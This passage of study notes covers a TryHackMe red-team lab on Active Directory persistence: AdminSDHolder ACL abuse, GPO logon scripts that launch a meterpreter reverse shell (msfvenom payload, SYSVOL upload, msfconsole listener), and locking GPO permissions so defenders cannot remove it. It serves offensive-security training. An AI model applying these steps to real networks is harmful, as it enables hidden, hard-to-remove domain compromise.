- Protected groups include privileged groups such as Domain Admins, Enterprice Admins, Administrators, and Schema Admins, you can find them [here](https://docs.microsoft.com/en-us/previous-versions/technet-magazine/ee361593(v=msdn.10))
- A process called `SDProp` takes the ACL of `AdminSDHolder` container and applies it to all protected groups every 60 minutes. We can thus write an ACE that will grant us full permissions on all protected gropus. 
- Everytime Blue team remove the inappropriate permission on the protected object or group, it reappears within in hour. Since this reconstruction occurs through normal AD processes, it would also not show any alert to the blue team, making it harder to pinpoint the source of the persistence.

### 7.2 Persisting with AdminSDHolder
- In order to deploy our persistence to the AdminSDHolder, we will use `Microsoft Management Console (MMC)`. To avoid kicking users out of their RDP sessions, it will be best to RDP into THMWRK1 using your low privileged creds, use the runas command to inject the Administrator creds, and then execute the MMC from this new terminal.
```powershell
# run as command
runas /netonly /user:thmchilddc.tryhackme.loc\Administrator cmd.exe
```
- Once you have an MMC window, add the users and group snap-in, Make sure to enable Advanced features (View-> Advanced FEatures).
- We can find the `AdminSDHolder` group under Domain -> System.
[mmc ADminSDHolder](/resources_redteam/mmc_adminsdholder.png)

- Navigate to the Security of the Group (right click -> properties --> security)
- Let's add our low privileged user and grant full control

## SDProp
- Now we just need to wait 60 minutes, and our user will have full control over all protected groups. This is because Security Descirptor Propagator (SDProp) service executes automatically every 60 minutes and will propagate this change to all Protected groups. However, since we do not like to wait, let's kick off the process manually using powershell. In the `C:\Tools` directory, a script `Invoke-ADSDPropagation` is provided.
```powershell
Import-Module .\Invoke-ADSDPropagation.ps1
Invoke-ASADPropagation
```
- Once done, give it a minute and then review the security permissions of the protected group such as Domian Admin Group, hope you can see yourself there.
- As can be seen, our low privileged user has full control over gruoup, you can verify that this will continue to propagate by removing your user from teh security permissions and rerunning the powershell script. Your user will be added again. 
- Interestingly, although we have permissions to modify the group, it does not automaticlly add us to the group.
- However, using our new permission, we can add ourselves to this group.


### 7.3 It is Going Downhill For the Blue team.
- Imagine combining this with the nesting groups of the previous task. Just as the Blue team revoking your access through numerous groups changes, 60 minute later, you can just do it all again.
- Unless the blue team understands that the permissions are being altered through the AdminSDHolder group, they would be scratching their heads every 60 minutes.
- Since the persistence propagates through a legitimate AD service, they would most likely be noen the wiser every time it happens. If you really want to persiste, you can grant full control to the domain Users group in the AdminSDHolder group, which means any low-privileged user would be granted full control over all protected Groups. Combining this with a Full DC sync means the blue team will have to reset every single credential in the doamin to flush us out completely.


## 8. Persistence through GPOs
- The last persistence techniques we will review is persistence through Group Policy Objects (GPOs).
- At this point, you should be familier with GPOs based on all the differenct enumeration, attack, and exploitation techniques we have discussed. However GPOs are also excellent for deploying persistence.

- Group Policy Management in AD provides a central mechanism to manage the local policy configuration of all domain joined machines. This includes configuration such as membership to restricted groups, firewall and AV configuration, and which scripts should be executed upon startup.
- While this is an excellent tool for the management, it can be targeted by attackers to deploy persistence across the entire estate. What is even worse is that attacker can often hide the GPO in such way that it becomes almost impossible to remove it.

### 8.1 Domain Wide Persistence.
- The following are some common GPO persistence techniques.
    - Restricted group membership - This could allow us administrative access to all hosts in the domain
    - Logon script deployment - This will ensure that we get a shell callback everytime a user authenicates to a host in the domain.

- There are many different hooks that can deployed, you can play around with GPOs to learn about other hooks. Since we already used the first hook, restricted group membership, in the exploiting AD room, let's now focus on the second hook.
- While having access to all hosts are nice, it can be even better by ensuring we get access to them when administrators are actively working on them. To do this, we will create a GPO that is linked to the Admins OU, which will allow us to get a shell on a host every time one of them authenticates to a host.


- Before we can create the GPO. We first need to create our shell, listener, and the actual bat file that will execute our shell. Let's start by generating a basic executable shell that we can use: `msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=persistad lport=4445 -f exe > <username>_shell.exe`

- Windows allows us to execute Batch or PowerShell scripts through the logon GPO. Batch scripts are often more stable than PowerShell scripts so lets create one that will copy our executable to the host and execute it once a user authenticates. Create the following script called <username>_script.bat on the AttackBox:
```powershell
copy \\za.tryhackme.loc\sysvol\za.tryhackme.loc\scripts\<username>_shell.exe C:\tmp\<username>_shell.exe && timeout /t 20 && C:\tmp\<username>_shell.exe
```
- You will see that the script executes three commands chained together with &&. The script will copy the binary from the SYSVOL directory to the local machine, then wait 20 seconds, before finally executing the binary.

- We can use SCP and our Administrator credentials to copy both scripts to the SYSVOL directory:
```powershell
$thm scp am0_shell.exe za\\Administrator@thmdc.za.tryhackme.loc:C:/Windows/SYSVOL/sysvol/za.tryhackme.loc/scripts/

$thm scp am0_script.bat za\\Administrator@thmdc.za.tryhackme.loc:C:/Windows/SYSVOL/sysvol/za.tryhackme.loc/scripts/
```

- Finally, let's start our MSF listener:
```bash
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST persistad; set LPORT 4445;exploit"
```
- With our prep now complete, we can finally create the GPO that will execute it. You will need to RDP into THMWRK1 and use a runas window running as the Administrator for the next steps.

### 8.2 GPO Creation
- The first step uses our Domain Admin account to open the Group Policy Management snap-in:
    - In your runas-spawned terminal, type MMC and press enter.
    - Click on File->Add/Remove Snap-in...
    - Select the Group Policy Management snap-in and click Add
    - Click OK

- While we can technically write our contents to the Default Domain Policy, which should propagate to all AD objects, we will take a more narrow approach for the task just to show the process. You can play around afterwards to apply the changes to the entire domain.

- We will write a GPO that will be applied to all Admins, so right-click on the `Admins` OU and select `Create a GPO in this domain`, and Link it here. Give your GPO a name such as `username - persisting GPO`:
[gpo persistence1](/resources_redteam/gpo_persistence1.png)


- Right-click on your policy and select `Enforced`. This will ensure that your policy will apply, even if there is a conflicting policy. This can help to ensure our GPO takes precedence, even if the blue team has written a policy that will remove our changes. Now you can right-click on your policy and select edit:
[gpo persistence2](/resources_redteam/gpo_persistence2.png)

- Let's get back to our Group Policy Management Editor:
    - Under User Configuration, expand Policies->Windows Settings.
    - Select Scripts (Logon/Logoff).
    - Right-click on Logon->Properties
    - Select the Scripts tab.
    - Click Add->Browse.
    - Let's navigate to where we stored our Batch and binary files:
    - Select your Batch file as the script and click Open and OK. Click Apply and OK. This will now ensure that every time one of the administrators (tier 2, 1, and 0) logs into any machine, we will get a callback.

- In order to simulate this, let's reset the password for one of the Tier 1 administrator accounts and authenticate to a server. Use any of the techniques you've learned in the previous AD rooms to either reset the password of one of the Tier 1 administrators. Once done, remember to start your MSF multi-handler, and let's test it out by RDPing into THMSERVER1 or THMSERVER2!

- Use your Tier 1 administrator credentials, RDP into one of the servers. If you give it another minute, you should get a callback on your multi-handler:

- Note: You need to create a Logon event for the GPO to execute. If you just closed your RDP session, that only performs a disconnect which means it would not trigger the GPO. Make sure to select navigate to sign out as shown below in order to terminate the session. This will ensure that a Logon event is generated when you reauthenticate:

### 8.3 Hiding in Plain Sight

- Now that we know that our persistence is working, it is time to make sure the blue team can't simply remove our persistence. Go back to your MMC windows, click on your policy and then click on Delegation:

[gpo persistence3](/resources_redteam/gpo_persistence3.png)

- By default, all administrators have the ability to edit GPOs. Let's remove these permissions:
    - Right-Click on ENTERPRISE DOMAIN CONTROLLERS and select Edit settings, delete, modify security.
    - Click on all other groups (except Authenticated Users) and click Remove.
- You should be left with delegation that looks like this:
[gpo persistence4](/resources_redteam/gpo_persistence4.png)
- Click on Advanced and remove the Created Owner from the permissions:
[gpo persistence5](/resources_redteam/gpo_persistence5.png)



- By default, all authenticated Users must have the ability to read the policy. This is required because otherwise, the policy could not be read by the user's account when they authenticate to apply User policies. If we did not have our logon script, we could also remove this permission to make sure that almost no one would be able to read our Policy.

- We could replace Authenticated Users with Domain Computers to ensure that computers can still read and apply the policy, but prevent any user from reading the policy. Let's do this to test, but remember this can result in you not getting a shell callback upon authentication since the user will not be able to read the PowerShell script, so make sure to test your shell before performing these steps. There is no going back after this:

    - Click Add.
    - Type Domain Computers, click Check Names and then OK.
    - Select Read permissions and click OK.
    - Click on Authenticated Users and click Remove.
    - Right after you perform these steps, you will get an error that you can no longer read your own policy:

- By performing these steps, we can ensure that even with the highest level of permissions, the blue team would not be able to remove our GPO unless they impersonated the machine account of a Domain Controller. This makes it extra hard to firstly discover, and even if they discover the GPO, it would be incredibly hard to remove. We don't even have the required permissions to interface with our policy anymore, so one will have to stay there until a network reset is performed. You can verify that the GPO is still applied by RDPing into one of the THMSERVERS.



## 9. Future Scope and Coclusion.
- There are several different ways that we can persist in AD. Some of these techniques persist better than others. In order to ensure that your persistence cannot be removed by the blue team, you will have to think creatively about your persistence. Furthermore, you should not wait until the full domain compromise to deploy persistence. After each round of lateral movement and privilege escalation, persistence should be deployed.

### 9.1 Additional Persistence Techniques

- In this network, we covered several techniques that can be used to persist in AD. This is by no means an exhaustive list. Here is a list of persistence techniques that also deserve mention:

    - [**Skeleton keys**](https://stealthbits.com/blog/unlocking-all-the-doors-to-active-directory-with-the-skeleton-key-attack/) - Using Mimikatz, we can deploy a skeleton key. Mimikatz created a default password that will work for any account in the domain. Normal passwords will still work, making it hard to know that this attack has taken place. This default password can be used to impersonate any account in the domain.
    - [**Directory Service Restore Mode (DSRM)**](https://adsecurity.org/?p=1714) - Domain controllers have an internal break glass administrator account called the DSRM account. This password is set when the server is promoted to a DC and is seldom changed. This password is used in cases of emergencies to recover the DC. An attacker can extract this password using Mimikatz and use this password to gain persistent administrative access to domain controllers in the environment.
    - [**Malicious Security Support Provider (SSP)**](https://adsecurity.org/?p=1760) - Exploiting the SSP interface, it is possible to add new SSPs. We can add Mimikatz's mimilib as an SSP that would log all credentials of authentication attempts to a file. We can specify a network location for logging, which would allow mimilib to send us credentials as users authenticate to the compromised host, providing persistence.
    - [**Computer Accounts**](https://adsecurity.org/?p=2753) - The passwords for machine accounts are normally rotated every 30 days. However, we can alter the password of a machine account which would stop the automatic rotation. Together with this, we can grant the machine account administrative access to other machines. This will allow us to use the computer account as a normal account, with the only sign of the persistence being the fact that the account has administrative rights over other hosts, which is often normal behaviour in AD, so that it may go undetected.

























